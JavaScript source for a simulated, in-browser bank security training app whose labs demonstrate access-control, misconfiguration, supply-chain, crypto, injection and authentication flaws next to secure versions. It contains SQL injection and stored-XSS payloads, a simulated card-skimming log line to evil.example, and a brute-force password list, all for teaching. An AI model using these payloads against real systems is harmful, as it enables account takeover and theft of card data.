/* =========================================================
   IronVault Bank — the 10 interactive labs
   Every "attack" here is simulated against fake, in-browser
   data. Nothing is sent anywhere; nothing touches a real system.
   ========================================================= */
(function () {
  "use strict";
  var KB = window.KB, esc = KB.esc, money = KB.money;

  function appShell(who) {
    return '<div class="bank-app"><div class="app-bar">' + KB.logo() +
      '<span>IronVault Online</span><span class="who">👤 ' + (who || "Hiba · 1002") + "</span></div>" +
      '<div class="app-body">';
  }
  var END = "</div></div>";
  function result(box, kind, html) { box.innerHTML = '<div class="result ' + kind + '">' + html + "</div>"; }
  function chips(list) {
    return '<div class="chips">' + list.map(function (c) {
      return '<button type="button" class="chip" data-v="' + esc(c[0]) + '">' + esc(c[1] || c[0]) + "</button>";
    }).join("") + "</div>";
  }
  function onChips(root, fn) {
    root.querySelectorAll(".chip").forEach(function (b) { b.addEventListener("click", function () { fn(b.getAttribute("data-v"), b); }); });
  }
  function q(root, sel) { return root.querySelector(sel); }
  function logLine(con, cls, text) {
    var d = document.createElement("div"); if (cls) d.className = cls; d.textContent = text; con.appendChild(d); con.scrollTop = con.scrollHeight;
  }
  function accountCard(u) {
    return '<div class="balance-card"><div class="small muted">Account <span class="mono">IVB-0000-' + u.id + "</span> · " + esc(u.name) +
      '</div><div class="amount">' + money(u.balance) + "</div></div>" +
      '<ul class="tx-list">' + u.tx.map(function (t) {
        return "<li><span>" + esc(t[0]) + '</span><span class="' + (t[1] >= 0 ? "plus" : "minus") + '">' + (t[1] >= 0 ? "+" : "") + money(t[1]) + "</span></li>";
      }).join("") + "</ul>";
  }
  function bufToHex(buf) { return Array.from(new Uint8Array(buf)).map(function (b) { return b.toString(16).padStart(2, "0"); }).join(""); }
  function hasSubtle() { return !!(window.crypto && window.crypto.subtle); }
  function pbkdf2Hex(password, saltBytes, iterations) {
    var enc = new TextEncoder();
    return crypto.subtle.importKey("raw", enc.encode(password), "PBKDF2", false, ["deriveBits"]).then(function (key) {
      return crypto.subtle.deriveBits({ name: "PBKDF2", salt: saltBytes, iterations: iterations, hash: "SHA-256" }, key, 256);
    }).then(bufToHex);
  }
  function hmacHex(keyStr, msg) {
    var enc = new TextEncoder();
    return crypto.subtle.importKey("raw", enc.encode(keyStr), { name: "HMAC", hash: "SHA-256" }, false, ["sign"]).then(function (k) {
      return crypto.subtle.sign("HMAC", k, enc.encode(msg));
    }).then(bufToHex);
  }

  var LABS = {};

  /* ---------------- A01 Broken Access Control ---------------- */
  LABS.A01 = function (root, mode) {
    var users = KB.freshUsers(), me = 1002;
    root.innerHTML = appShell() +
      '<div class="addr-bar"><span class="lock">🔒</span><span>ironvault.example/account?id=</span>' +
      '<input id="a01id" value="1002" inputmode="numeric" aria-label="account id"><button class="btn small" id="a01go">Open</button></div>' +
      '<div class="small muted" style="margin-top:8px">Try other IDs:</div>' +
      chips([["1001"], ["1002", "1002 (mine)"], ["1003"], ["1005"], ["9999"]]) +
      '<div id="a01view"></div><div id="a01res"></div>' + END;
    var view = q(root, "#a01view"), res = q(root, "#a01res"), input = q(root, "#a01id");
    function open(id) {
      id = String(id).trim(); input.value = id; res.innerHTML = "";
      var u = KB.byId(users, id);
      if (!u) { view.innerHTML = ""; return result(res, "info", "🔍 <b>404</b> — no account with that ID."); }
      if (mode === "secure" && u.id !== me) {
        view.innerHTML = "";
        return result(res, "good", "🚫 <b>403 Forbidden</b> — this account isn't yours. The server checked the session, refused the request and logged the attempt.");
      }
      view.innerHTML = accountCard(u);
      if (u.id !== me) result(res, "bad", "🚨 You are signed in as <b>Hiba</b>, but you can see <b>" + esc(u.name) + "</b>'s whole account just by changing a number in the URL. The server never checked ownership.");
      else result(res, "info", "👋 This is your account. Now change the number in the URL.");
    }
    q(root, "#a01go").addEventListener("click", function () { open(input.value); });
    input.addEventListener("keydown", function (e) { if (e.key === "Enter") open(input.value); });
    onChips(root, open);
    open(me);
  };

  /* ---------------- A02 Security Misconfiguration ---------------- */
  LABS.A02 = function (root, mode) {
    var users = KB.freshUsers();
    root.innerHTML = appShell("Visitor") +
      '<div class="addr-bar"><span class="lock">🔒</span><span>ironvault.example</span>' +
      '<input id="a02p" value="/" aria-label="path"><button class="btn small" id="a02go">Open</button></div>' +
      chips([["/"], ["/admin"], ["/.env"], ["/debug"], ["/backup.zip"]]) +
      '<div id="a02view" style="margin-top:10px"></div>' + END;
    var view = q(root, "#a02view"), input = q(root, "#a02p");
    var envFile = "# FAKE demo secrets — not real\nDB_HOST=10.0.3.17\nDB_USER=ironvault_app\nDB_PASSWORD=vault-pass-123\nJWT_SECRET=super-secret-jwt\nCLOUD_ACCESS_KEY=FAKEKEY-DEMO-ONLY-0000\nDEBUG=true";
    var debugInfo = JSON.stringify({ debug: true, server: "VaultServer 1.0.3", framework: "VaultFramework 0.9 (2019)", db: "postgres://ironvault_app@10.0.3.17:5432/bank", stackTraces: "on", adminDefaultPassword: "unchanged" }, null, 2);
    function notFound() { view.innerHTML = '<div class="result good">🛡️ <b>404 Not Found</b> — this page doesn\'t exist publicly. The admin panel is reachable only from the bank\'s internal network with MFA, and config files are never deployed.</div>'; }
    function adminLogin() {
      view.innerHTML = '<h3>🔐 Admin panel</h3><label>Username</label><input type="text" id="a02u" class="input-ltr" value="admin">' +
        '<label>Password</label><input type="password" id="a02pw" class="input-ltr" placeholder="admin">' +
        '<div class="actions" style="margin-top:10px"><button class="btn orange" id="a02login">Sign in</button><span class="small muted">Hint: try the default password <code>admin</code></span></div><div id="a02r"></div>';
      q(view, "#a02login").addEventListener("click", function () {
        var u = q(view, "#a02u").value, p = q(view, "#a02pw").value, r = q(view, "#a02r");
        if (u === "admin" && p === "admin") {
          r.innerHTML = '<div class="result bad">🚨 You\'re in the admin panel with the default password nobody ever changed!</div>' +
            '<div class="table-scroll"><table class="data"><tr><th>Account</th><th>Name</th><th>Balance</th></tr>' +
            users.map(function (x) { return '<tr><td class="mono">' + x.id + "</td><td>" + esc(x.name) + '</td><td class="mono">' + money(x.balance) + "</td></tr>"; }).join("") +
            "</table></div>";
        } else r.innerHTML = '<div class="result info">Wrong credentials. (Try admin / admin)</div>';
      });
    }
    function open(p) {
      p = String(p).trim() || "/"; if (p[0] !== "/") p = "/" + p; input.value = p;
      if (p === "/") { view.innerHTML = '<div class="result info">🏦 Welcome to IronVault Bank. Try the hidden paths in the buttons above.</div>'; return; }
      if (mode === "secure") return notFound();
      if (p === "/admin") return adminLogin();
      if (p === "/.env") { view.innerHTML = '<div class="result bad">🚨 The secrets file is published on the internet! (Values are fake.)</div><pre>' + esc(envFile) + "</pre>"; return; }
      if (p === "/debug") { view.innerHTML = '<div class="result bad">🚨 Debug mode is on in production and reveals the database address and software versions.</div><pre>' + esc(debugInfo) + "</pre>"; return; }
      if (p === "/backup.zip") { view.innerHTML = '<div class="result bad">🚨 A forgotten backup anyone can download: <code>backup.zip (2.4 MB)</code> — no real file exists in this demo.</div>'; return; }
      view.innerHTML = '<div class="result info">404 — ' + esc(p) + ' not found.</div><pre>Error: Route not found\n    at Router.handle (/srv/ironvault/app/router.js:88:11)\n    DEBUG MODE ON — framework VaultFramework 0.9</pre>';
    }
    q(root, "#a02go").addEventListener("click", function () { open(input.value); });
    input.addEventListener("keydown", function (e) { if (e.key === "Enter") open(input.value); });
    onChips(root, open);
    open("/");
  };

  /* ---------------- A03 Software Supply Chain Failures ---------------- */
  LABS.A03 = function (root, mode) {
    var deps = [
      ["vault-charts.js", "@latest", "2.4.1", "🚨 Hijacked: version 9.9.9 published 2h ago by an unknown account", "2.4.1 pinned + SRI ✅"],
      ["jQuery", "1.8.3", "3.7.1", "⚠️ Outdated: known XSS flaws (CVE-2020-11022 and others)", "3.7.1 ✅"],
      ["lodash", "4.17.15", "4.17.21", "⚠️ Outdated: prototype pollution (CVE-2020-8203)", "4.17.21 ✅"],
      ["Apache Struts (server)", "2.3.31", "—", "⚠️ Same class of flaw used in the Equifax breach (CVE-2017-5638)", "Supported, patched release ✅"]
    ];
    root.innerHTML = appShell() +
      "<h3>💳 Pay a bill</h3>" +
      '<label for="a03card">Card number (type fake digits)</label><input type="text" id="a03card" class="input-ltr" placeholder="4000 1234 5678 9010" autocomplete="off">' +
      '<label for="a03name">Name on card</label><input type="text" id="a03name" autocomplete="off" placeholder="Hiba">' +
      '<div class="console-title">📡 Page load log</div><div class="console" id="a03load"></div>' +
      '<div class="console-title">🕶️ Attacker panel (evil.example)</div><div class="console" id="a03evil">… waiting for data</div>' +
      '<div class="console-title">📦 Dependencies</div><div class="table-scroll"><table class="data"><tr><th>Library</th><th>Version</th><th>Status</th></tr>' +
      deps.map(function (d) {
        return '<tr><td class="mono">' + esc(d[0]) + '</td><td class="mono">' + esc(mode === "secure" ? (d[2] === "—" ? "latest LTS" : d[2]) : d[1]) + "</td><td>" + esc(mode === "secure" ? d[4] : d[3]) + "</td></tr>";
      }).join("") + "</table></div><div id=\"a03res\"></div>" + END;
    var load = q(root, "#a03load"), evil = q(root, "#a03evil"), res = q(root, "#a03res");
    var url = mode === "secure" ? "https://cdn.vault-cdn.example/vault-charts@2.4.1/vault-charts.js" : "https://cdn.vault-cdn.example/vault-charts@latest/vault-charts.js";
    load.textContent = "";
    logLine(load, "", "GET " + url);
    if (mode === "secure") {
      logLine(load, "warn", "Expected integrity: sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K…");
      logLine(load, "warn", "Received file hash:  sha384-Zk3c9QpL0mWv2Rb8yTn4XeHq1sA7uJd…");
      logLine(load, "err", "✖ Failed to find a valid digest in the 'integrity' attribute. The resource has been blocked.");
      logLine(load, "ok", "✔ The page works without the hijacked library. The dev team has been alerted.");
      result(res, "good", "🛡️ The browser refused to run the file because its hash doesn't match the one pinned in the page. Type in the form: nothing gets stolen.");
    } else {
      logLine(load, "", "200 OK — vault-charts v9.9.9 (published 2h ago by unknown-maintainer)");
      logLine(load, "warn", "No integrity attribute. Script executed with full access to the page.");
      result(res, "info", "Type a fake card number and watch the attacker panel.");
    }
    var first = true;
    function steal() {
      if (mode === "secure") return;
      if (first) { evil.textContent = ""; first = false; }
      logLine(evil, "err", "[" + KB.nowTime() + "] POST https://evil.example/collect  card=" + q(root, "#a03card").value + "  name=" + q(root, "#a03name").value);
      result(res, "bad", "🚨 The hijacked third-party library reads everything you type and sends it to the attacker (simulated — nothing is actually sent). The bank didn't write a single malicious line; it trusted a library it never verified.");
    }
    q(root, "#a03card").addEventListener("input", steal);
    q(root, "#a03name").addEventListener("input", steal);
  };

  /* ---------------- A04 Cryptographic Failures ---------------- */
  LABS.A04 = function (root, mode) {
    var users = KB.freshUsers();
    var rainbow = {}; ["123456", "password", "12345678", "qwerty", "sunshine", "iloveyou", "111111", "abc123"].forEach(function (p) { rainbow[md5(p)] = p; });
    var html = appShell("Security team") + '<div class="result bad" style="margin-top:0">📂 The <code>users</code> table has leaked from the database (fake data).</div>';
    if (mode === "vuln") {
      html += '<div class="table-scroll"><table class="data" id="a04t"><tr><th>user</th><th class="mono">password (Base64)</th><th class="mono">password_md5</th></tr>' +
        users.map(function (u) { return '<tr><td class="mono">' + u.username + '</td><td class="mono b64">' + btoa(u.password) + '</td><td class="mono md">' + md5(u.password) + "</td></tr>"; }).join("") +
        '</table></div><div class="actions" style="margin-top:10px"><button class="btn red small" id="a04b64">Decode Base64</button><button class="btn red small" id="a04md5">Crack MD5 with a lookup table</button></div>';
    } else {
      html += '<div class="table-scroll"><table class="data" id="a04t"><tr><th>user</th><th class="mono">salt</th><th class="mono">PBKDF2-SHA256 (600,000)</th></tr>' +
        users.map(function (u) { return '<tr><td class="mono">' + u.username + '</td><td class="mono salt">…</td><td class="mono hash">computing…</td></tr>'; }).join("") +
        '</table></div><div class="actions" style="margin-top:10px"><button class="btn mint small" id="a04try">Try to crack</button></div>';
    }
    html += '<div id="a04res"></div><hr class="sep">' +
      '<h3>🧪 Try it yourself</h3><label for="a04in">Type a password</label><input type="text" id="a04in" class="input-ltr" value="123456">' +
      '<div class="actions" style="margin-top:8px"><button class="btn small" id="a04calc">Hash it</button></div><div class="console" id="a04out"></div>' + END;
    root.innerHTML = html;
    var res = q(root, "#a04res"), out = q(root, "#a04out");
    if (mode === "vuln") {
      q(root, "#a04b64").addEventListener("click", function () {
        root.querySelectorAll("td.b64").forEach(function (td) { td.textContent = atob(td.textContent) + "  ←"; td.style.color = "var(--red)"; });
        result(res, "bad", "🚨 Base64 is just <b>encoding</b>; it reverses instantly with no key. Every password is now visible.");
      });
      q(root, "#a04md5").addEventListener("click", function () {
        var n = 0;
        root.querySelectorAll("td.md").forEach(function (td) {
          var h = td.getAttribute("data-h") || td.textContent; td.setAttribute("data-h", h);
          if (rainbow[h]) { n++; td.innerHTML = '<span class="minus">' + esc(rainbow[h]) + "</span> <span class=\"muted\">(" + h.slice(0, 10) + "…)</span>"; }
        });
        result(res, "bad", "🚨 " + n + " passwords cracked instantly with a lookup table of common passwords. Notice that <b>duaa</b> and <b>omar</b> have exactly the same MD5 because their passwords are identical, so cracking one reveals the other.");
      });
    } else {
      var rows = root.querySelectorAll("#a04t tr");
      if (!hasSubtle()) {
        result(res, "info", "Your browser doesn't expose Web Crypto here. Open the site over https (for example GitHub Pages) to see the live computation.");
      } else {
        users.reduce(function (p, u, i) {
          return p.then(function () {
            var salt = crypto.getRandomValues(new Uint8Array(16));
            return pbkdf2Hex(u.password, salt, 600000).then(function (h) {
              var tr = rows[i + 1];
              tr.querySelector(".salt").textContent = bufToHex(salt).slice(0, 12) + "…";
              tr.querySelector(".hash").textContent = h.slice(0, 24) + "…";
            });
          });
        }, Promise.resolve()).then(function () {
          result(res, "info", "✅ Notice: <b>duaa</b> and <b>omar</b> share the same password, yet their hashes are completely different thanks to the random salt.");
        });
      }
      q(root, "#a04try").addEventListener("click", function () {
        result(res, "good", "🛡️ No lookup table helps here: every user has a different salt and every guess costs 600,000 hash rounds. Even a weak password like 123456 takes real time and effort per account (which is why we also block weak passwords, see A07).");
      });
    }
    q(root, "#a04calc").addEventListener("click", function () {
      var pw = q(root, "#a04in").value; out.textContent = "";
      logLine(out, "err", "Base64 : " + btoa(unescape(encodeURIComponent(pw))) + "   (reverses instantly)");
      logLine(out, "err", "MD5    : " + md5(pw) + "   (same password = same output, always)");
      if (hasSubtle()) {
        var salt = crypto.getRandomValues(new Uint8Array(16));
        logLine(out, "", "PBKDF2 : computing (600,000 iterations)…");
        var t0 = performance.now();
        pbkdf2Hex(pw, salt, 600000).then(function (h) {
          logLine(out, "ok", "PBKDF2 : salt=" + bufToHex(salt).slice(0, 12) + "…  hash=" + h.slice(0, 32) + "…  (" + Math.round(performance.now() - t0) + " ms)");
          logLine(out, "ok", "Press Hash it again: the PBKDF2 output changes because the salt is new; MD5 never does.");
        });
      }
    });
  };

  /* ---------------- A05 Injection (SQLi + XSS) ---------------- */
  // A tiny, honest SQL WHERE-clause evaluator over the fake users table.
  function sqlWhere(where, rows) {
    var toks = [], i = 0, s = where;
    while (i < s.length) {
      var c = s[i];
      if (/\s/.test(c)) { i++; continue; }
      if (c === "-" && s[i + 1] === "-") break; // comment: ignore the rest
      if (c === "'") {
        var j = i + 1, val = "";
        while (true) {
          if (j >= s.length) throw new Error("unterminated string literal near: " + s.slice(i, i + 20));
          if (s[j] === "'" && s[j + 1] === "'") { val += "'"; j += 2; continue; }
          if (s[j] === "'") break;
          val += s[j++];
        }
        toks.push({ t: "str", v: val }); i = j + 1; continue;
      }
      if (c === "=") { toks.push({ t: "op", v: "=" }); i++; continue; }
      if (c === "(" || c === ")") { toks.push({ t: c }); i++; continue; }
      var m = /^[A-Za-z_][A-Za-z_0-9]*|^[0-9]+/.exec(s.slice(i));
      if (m) {
        var w = m[0], up = w.toUpperCase();
        if (up === "AND" || up === "OR") toks.push({ t: up });
        else if (/^[0-9]+$/.test(w)) toks.push({ t: "num", v: w });
        else toks.push({ t: "id", v: w.toLowerCase() });
        i += w.length; continue;
      }
      throw new Error("syntax error near: " + s.slice(i, i + 15));
    }
    var p = 0;
    function peek() { return toks[p]; }
    function prim() {
      var t = toks[p++];
      if (!t) throw new Error("syntax error: unexpected end of query");
      if (t.t === "(") { var e = orE(); if (!toks[p] || toks[p++].t !== ")") throw new Error("syntax error: missing )"); return e; }
      if (t.t === "str" || t.t === "num") return function () { return t.v; };
      if (t.t === "id") { if (["username", "password", "id"].indexOf(t.v) < 0) throw new Error('column "' + t.v + '" does not exist'); return function (r) { return String(r[t.v]); }; }
      throw new Error("syntax error near: " + (t.v || t.t));
    }
    function cmp() {
      var a = prim();
      if (peek() && peek().t === "op") { p++; var b = prim(); return function (r) { return String(a(r)) === String(b(r)); }; }
      return function (r) { var v = a(r); return v !== "" && v !== "0"; };
    }
    function andE() { var a = cmp(); while (peek() && peek().t === "AND") { p++; var b = cmp(), x = a; a = (function (x, b) { return function (r) { return x(r) && b(r); }; })(x, b); } return a; }
    function orE() { var a = andE(); while (peek() && peek().t === "OR") { p++; var b = andE(), x = a; a = (function (x, b) { return function (r) { return x(r) || b(r); }; })(x, b); } return a; }
    var expr = orE();
    if (p < toks.length) throw new Error("syntax error near: " + (toks[p].v || toks[p].t));
    return rows.filter(expr);
  }
  LABS.sqlWhere = sqlWhere;

  LABS.A05 = function (root, mode) {
    var users = KB.freshUsers();
    var payload = '<img src=x onerror="parent.postMessage(\'cookie: \'+fakeCookie,\'*\');this.outerHTML=\'<b style=color:#d0142c>⚠ Attacker code is running here!</b>\'">';
    root.innerHTML = appShell("Visitor") +
      "<h3>1 · Sign in — SQL injection</h3>" +
      '<label for="a05u">Username</label><input type="text" id="a05u" class="input-ltr" value="hiba" autocomplete="off">' +
      '<label for="a05p">Password</label><input type="text" id="a05p" class="input-ltr" value="wrong" autocomplete="off">' +
      '<div class="small muted" style="margin-top:8px">Ready-made payloads for the username:</div>' +
      chips([["' OR '1'='1' --"], ["ahmad' --"], ["sara' OR 'x'='x"], ["hiba"]]) +
      '<div class="actions"><button class="btn orange" id="a05go">Sign in</button></div>' +
      '<div class="console-title">🗄️ Query sent to the database</div><pre id="a05sql"></pre><div id="a05res"></div>' +
      '<hr class="sep">' +
      "<h3>2 · Transfer note — stored XSS</h3>" +
      '<label for="a05note">Note Hiba attaches to a transfer to Ahmad</label><textarea id="a05note" rows="3" class="input-ltr">Thanks for lunch!</textarea>' +
      '<div class="actions" style="margin-top:8px"><button class="btn small ghost" id="a05pl">Load attacker payload</button><button class="btn orange small" id="a05send">Send</button></div>' +
      '<div class="console-title">📱 What Ahmad sees in the transaction list</div><iframe class="xss-frame" id="a05frame" sandbox="allow-scripts" title="recipient view"></iframe>' +
      '<div class="console-title">🕶️ Attacker server</div><div class="console" id="a05evil">… nothing yet</div><div id="a05res2"></div>' + END;
    var u = q(root, "#a05u"), pw = q(root, "#a05p"), sqlBox = q(root, "#a05sql"), res = q(root, "#a05res");
    function buildSql() {
      if (mode === "secure") {
        sqlBox.textContent = "SELECT * FROM users WHERE username = ? AND password_hash = ?\n-- params: [" + JSON.stringify(u.value) + ", hash(" + JSON.stringify(pw.value) + ")]";
      } else {
        sqlBox.textContent = "SELECT * FROM users WHERE username='" + u.value + "' AND password='" + pw.value + "'";
      }
    }
    u.addEventListener("input", buildSql); pw.addEventListener("input", buildSql);
    onChips(root, function (v) { u.value = v; buildSql(); });
    buildSql();
    q(root, "#a05go").addEventListener("click", function () {
      buildSql();
      if (mode === "secure") {
        var hit = users.filter(function (x) { return x.username === u.value && x.password === pw.value; });
        if (hit.length) result(res, "info", "✅ Valid sign-in as " + esc(hit[0].name) + ".");
        else result(res, "good", "🛡️ No user is literally named <code>" + esc(u.value) + "</code>. The input was treated as a value only, so the shape of the query never changed. (The password itself never reaches the database, only its hash.)");
        return;
      }
      var where = sqlBox.textContent.split(" WHERE ")[1];
      try {
        var rows = sqlWhere(where, users);
        if (!rows.length) return result(res, "info", "❌ Wrong username or password. (0 rows)");
        var who = rows[0];
        var injected = !(who.username === u.value && who.password === pw.value);
        result(res, injected ? "bad" : "info",
          (injected ? "🚨 <b>Login bypassed!</b> " : "✅ ") + "The query returned " + rows.length + " row(s) and the app signed you in as the first one: <b>" + esc(who.name) + "</b> (" + esc(who.username) + ")" +
          (injected ? ". The <code>--</code> turned the rest of the query (the password check) into a comment, or the <code>OR</code> made the condition always true." : "."));
      } catch (e) {
        result(res, "bad", "💥 A database error was shown to the user: <code>" + esc(e.message) + "</code><br>That alone tells an attacker their input changes the shape of the query.");
      }
    });

    // XSS part
    var frame = q(root, "#a05frame"), evil = q(root, "#a05evil"), res2 = q(root, "#a05res2");
    var firstEvil = true;
    function render(note) {
      var body = mode === "secure" ? esc(note) : note;
      frame.srcdoc = '<!doctype html><html><head><meta charset="utf-8"><style>body{font-family:system-ui,sans-serif;background:#fff;color:#0f1626;margin:10px}.tx{background:#f2f5fb;border:1px solid #d9e0ee;border-radius:10px;padding:10px}</style>' +
        "<script>var fakeCookie='session=hiba-7f3a9c (FAKE)';<\/script></head><body><div class=\"tx\"><b>Incoming transfer from Hiba: 25.00 JOD</b><div>Note: " + body + "</div></div></body></html>";
    }
    function onMsg(ev) {
      if (ev.source !== frame.contentWindow) return;
      if (firstEvil) { evil.textContent = ""; firstEvil = false; }
      logLine(evil, "err", "[" + KB.nowTime() + "] received from victim page → " + String(ev.data));
      result(res2, "bad", "🚨 The note wasn't shown as text; it ran as code on Ahmad's screen and sent Ahmad's (fake) cookie to the attacker, who can now hijack the session. (In this demo the code runs inside a sandboxed frame.)");
    }
    window.addEventListener("message", onMsg);
    LABS._cleanup = function () { window.removeEventListener("message", onMsg); };
    q(root, "#a05pl").addEventListener("click", function () { q(root, "#a05note").value = payload; });
    q(root, "#a05send").addEventListener("click", function () {
      var note = q(root, "#a05note").value;
      render(note);
      if (mode === "secure") result(res2, "good", "🛡️ The note was rendered as plain text (textContent / escaping). <code>&lt;</code> and <code>&gt;</code> are no longer HTML, so nothing runs.");
      else if (!/[<>]/.test(note)) result(res2, "info", "Note sent. Now try Load attacker payload.");
      else res2.innerHTML = "";
    });
    render("Thanks for lunch!");
  };

  /* ---------------- A06 Insecure Design ---------------- */
  LABS.A06 = function (root, mode) {
    var users = KB.freshUsers(), me = KB.byId(users, 1002), sentToday = 0, LIMIT = 1200;
    root.innerHTML = appShell() +
      "<h3>💸 Transfer money</h3>" +
      '<label for="a06to">To</label><select id="a06to">' + users.filter(function (x) { return x.id !== 1002; }).map(function (x) { return '<option value="' + x.id + '">' + esc(x.name) + " — " + x.id + "</option>"; }).join("") + "</select>" +
      '<label for="a06amt">Amount (JOD)</label><input type="text" id="a06amt" class="input-ltr" value="-500" inputmode="decimal">' +
      chips([["-500"], ["50000"], ["200"], ["800"]]) +
      '<div class="actions"><button class="btn orange" id="a06go">Transfer</button></div>' +
      '<div id="a06confirm"></div><div id="a06bal"></div><div id="a06res"></div>' + END;
    var res = q(root, "#a06res"), bal = q(root, "#a06bal"), conf = q(root, "#a06confirm");
    function showBal() {
      var to = KB.byId(users, q(root, "#a06to").value);
      bal.innerHTML = '<div class="grid grid-2" style="margin-top:12px"><div class="balance-card" style="margin:0"><div class="small muted">Hiba (you)</div><div class="amount" style="font-size:22px">' + money(me.balance) +
        '</div></div><div class="balance-card alt" style="margin:0"><div class="small muted">' + esc(to.name) + '</div><div class="amount" style="font-size:22px">' + money(to.balance) + "</div></div></div>" +
        (mode === "secure" ? '<div class="small muted" style="margin-top:8px">Sent today: <span class="mono">' + money(sentToday) + " / " + money(LIMIT) + "</span></div>" : "");
    }
    function doTransfer(to, amt) { me.balance -= amt; to.balance += amt; sentToday += amt; showBal(); }
    q(root, "#a06to").addEventListener("change", showBal);
    onChips(root, function (v) { q(root, "#a06amt").value = v; });
    q(root, "#a06go").addEventListener("click", function () {
      conf.innerHTML = "";
      var to = KB.byId(users, q(root, "#a06to").value), amt = parseFloat(q(root, "#a06amt").value);
      if (isNaN(amt)) return result(res, "info", "Enter a number.");
      if (mode === "vuln") {
        var before = me.balance; doTransfer(to, amt);
        if (amt < 0) return result(res, "bad", "🚨 The negative amount reversed the transfer: instead of paying, Hiba <b>pulled " + money(-amt) + " out of " + esc(to.name) + "'s account</b> without their permission.");
        if (amt > before) return result(res, "bad", "🚨 More than the balance was transferred, so Hiba's balance went negative. No daily limit and no confirmation step.");
        return result(res, "info", "Transferred instantly, with no confirmation at all.");
      }
      if (!(amt > 0)) return result(res, "good", "🛡️ Rejected: the amount must be greater than zero.");
      if (amt > me.balance) return result(res, "good", "🛡️ Rejected: insufficient funds.");
      if (sentToday + amt > LIMIT) return result(res, "good", "🛡️ Rejected: this transfer would exceed the daily limit of <span class=\"mono\">" + money(LIMIT) + "</span>.");
      if (amt >= 500) {
        res.innerHTML = "";
        conf.innerHTML = '<div class="result info">⚠️ Large amount: you are sending <b class="mono">' + money(amt) + "</b> to <b>" + esc(to.name) + "</b>. Type the amount again to confirm:" +
          '<input type="text" id="a06c" class="input-ltr" style="margin-top:8px"><div class="actions" style="margin-top:8px"><button class="btn mint small" id="a06ok">Confirm</button><button class="btn ghost small" id="a06no">Cancel</button></div></div>';
        q(conf, "#a06ok").addEventListener("click", function () {
          if (parseFloat(q(conf, "#a06c").value) !== amt) return result(res, "good", "🛡️ The confirmation doesn't match. Nothing was executed.");
          conf.innerHTML = ""; doTransfer(to, amt); result(res, "good", "✅ Transferred after confirmation.");
        });
        q(conf, "#a06no").addEventListener("click", function () { conf.innerHTML = ""; result(res, "info", "Transfer cancelled."); });
        return;
      }
      doTransfer(to, amt); result(res, "good", "✅ Transferred within the rules.");
    });
    showBal();
  };

  /* ---------------- A07 Authentication Failures ---------------- */
  LABS.A07 = function (root, mode) {
    var list = ["password", "12345678", "qwerty", "111111", "iloveyou", "abc123", "000000", "duaa2020", "123456", "letmein"];
    var target = KB.byName(KB.freshUsers(), "duaa"), timer = null;
    root.innerHTML = appShell("Attacker 🕶️") +
      "<h3>🔨 Password-guessing attack on <span class=\"mono\">duaa</span></h3>" +
      '<div class="actions"><button class="btn red" id="a07go">Start brute-force attack</button><button class="btn ghost small" id="a07leak">Attacker already knows the password (leaked)</button></div>' +
      '<div class="progress"><div id="a07bar"></div></div><div class="console" id="a07con"></div><div id="a07otp"></div><div id="a07res"></div>' +
      '<hr class="sep"><h3>🔑 Set a new password</h3>' +
      '<input type="text" id="a07new" class="input-ltr" value="123456"><div class="actions" style="margin-top:8px"><button class="btn small" id="a07set">Save</button></div><div id="a07res2"></div>' + END;
    var con = q(root, "#a07con"), bar = q(root, "#a07bar"), res = q(root, "#a07res"), otp = q(root, "#a07otp");
    LABS._cleanup = function () { if (timer) clearInterval(timer); };
    function askOtp() {
      var code = String(Math.floor(100000 + Math.random() * 900000));
      otp.innerHTML = '<div class="phone-otp">📱 Duaa\'s real phone: "Your IronVault sign-in code is <b>' + code + '</b>"</div>' +
        '<label for="a07code">The attacker needs the code:</label><input type="text" id="a07code" class="input-ltr" value="000000"><div class="actions" style="margin-top:8px"><button class="btn small" id="a07cgo">Verify</button></div>';
      q(otp, "#a07cgo").addEventListener("click", function () {
        if (q(otp, "#a07code").value.trim() === code) result(res, "info", "Code correct. (In real life the code goes only to the account owner's phone; the attacker never sees it.)");
        else result(res, "good", "🛡️ Wrong code. The password alone wasn't enough: multi-factor authentication stopped the attacker.");
      });
    }
    q(root, "#a07go").addEventListener("click", function () {
      if (timer) clearInterval(timer);
      con.textContent = ""; res.innerHTML = ""; otp.innerHTML = ""; var i = 0, fails = 0;
      timer = setInterval(function () {
        var guess = list[i]; i++; bar.style.width = (i / list.length * 100) + "%";
        if (mode === "secure" && fails >= 5) {
          clearInterval(timer);
          logLine(con, "warn", "POST /login user=duaa → 423 Locked (15 min)");
          return result(res, "good", "🛡️ The account was locked after 5 wrong attempts, and Duaa and the security team were alerted. The attacker needs thousands of guesses, and every 5 of them now cost 15 minutes.");
        }
        if (guess === target.password) {
          clearInterval(timer);
          logLine(con, "ok", "POST /login user=duaa pass=" + guess + " → 200 OK ✔");
          if (mode === "secure") { result(res, "info", "Password correct, but a second factor is required."); askOtp(); }
          else result(res, "bad", "🚨 The attacker got into Duaa's account after only " + i + " attempts. No lockout, no slowdown, no MFA, and 123456 is one of the most common passwords in the world.");
          return;
        }
        fails++;
        logLine(con, "err", "POST /login user=duaa pass=" + guess + " → 401 " + (mode === "secure" ? "(attempt " + fails + "/5)" : ""));
        if (i >= list.length) clearInterval(timer);
      }, 280);
    });
    q(root, "#a07leak").addEventListener("click", function () {
      if (timer) clearInterval(timer);
      con.textContent = ""; otp.innerHTML = ""; bar.style.width = "100%";
      logLine(con, "ok", "POST /login user=duaa pass=123456 → 200 OK ✔");
      if (mode === "secure") { result(res, "info", "Password correct (leaked from another site), but a second factor is required."); askOtp(); }
      else result(res, "bad", "🚨 A password leaked from another site is enough on its own. There is no MFA.");
    });
    q(root, "#a07set").addEventListener("click", function () {
      var v = q(root, "#a07new").value, r2 = q(root, "#a07res2");
      if (mode === "vuln") { r2.innerHTML = v ? '<div class="result bad">🚨 Saved! The system accepted "' + esc(v) + '" with no rules at all.</div>' : '<div class="result info">Type something.</div>'; return; }
      var problems = [];
      if (v.length < 12) problems.push("at least 12 characters (long passphrases are best)");
      if (list.indexOf(v.toLowerCase()) >= 0 || /^(.)\1+$/.test(v) || /^(0?123456789?|abcdef)/i.test(v)) problems.push("not a common or breached password");
      if (/duaa|ironvault/i.test(v)) problems.push("not containing your name or the bank's name");
      r2.innerHTML = problems.length ? '<div class="result good">🛡️ Rejected. It must be ' + problems.map(esc).join("; ") + ".</div>" :
        '<div class="result good">✅ Good password. It will be stored safely (see A04).</div>';
    });
  };

  /* ---------------- A08 Software or Data Integrity Failures ---------------- */
  LABS.A08 = function (root, mode) {
